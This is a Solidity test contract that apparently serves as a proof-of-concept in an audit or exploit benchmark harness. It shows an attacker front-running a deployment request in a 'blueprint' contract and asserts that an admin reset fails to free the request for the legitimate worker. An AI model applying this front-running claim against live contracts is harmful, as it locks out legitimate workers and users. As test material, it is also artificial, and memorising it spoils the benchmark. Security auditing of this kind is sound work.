// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L12_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 10e18);

        mockToken.mint(USER, 1000e18);
        vm.prank(USER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid) private returns (bytes32) {
        vm.prank(USER);
        return blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            address(0),
            "https://server.example",
            address(mockToken)
        );
    }

    function _probeLegitClaim(bytes32 pid, bytes32 req) private returns (bool) {
        vm.prank(LEGIT_WORKER);
        return _probe(
            "legitWorkerClaimsDeployment",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _configurePayment();

        // Before attack: a legitimate worker can claim a fresh deployment request.
        bytes32 pid1 = bytes32(uint256(1));
        bytes32 req1 = _createRequest(pid1);
        bool okBefore = _probeLegitClaim(pid1, req1);
        assertTrue(okBefore, "legit worker should claim fresh request before attack");

        // Attack: malicious worker claims a fresh request first.
        bytes32 pid2 = bytes32(uint256(2));
        bytes32 req2 = _createRequest(pid2);
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Admin remediation attempt: resetAgentCreationStatus only touches
        // whitelistUsers and nftTokenIdMap, not requestDeploymentStatus.
        blueprint.resetAgentCreationStatus(USER, 0);

        (bool ok, bytes memory ret) = address(blueprint).staticcall(
            abi.encodeWithSignature("requestDeploymentStatus(bytes32)", req2)
        );
        assertTrue(ok, "status read failed");
        (uint8 status, address deployWorker) = abi.decode(ret, (uint8, address));
        assertEq(status, 2, "request should remain Pickup");
        assertEq(deployWorker, ATTACKER, "request should remain bound to attacker");

        // After attack and admin reset: legitimate worker cannot claim the fresh request.
        bool okAfter = _probeLegitClaim(pid2, req2);
        assertFalse(okAfter, "legit worker must be blocked after attacker claim and admin reset");

        _impact("cond_front_run", 1);
        _impact("cond_admin_action", 1);
    }
}
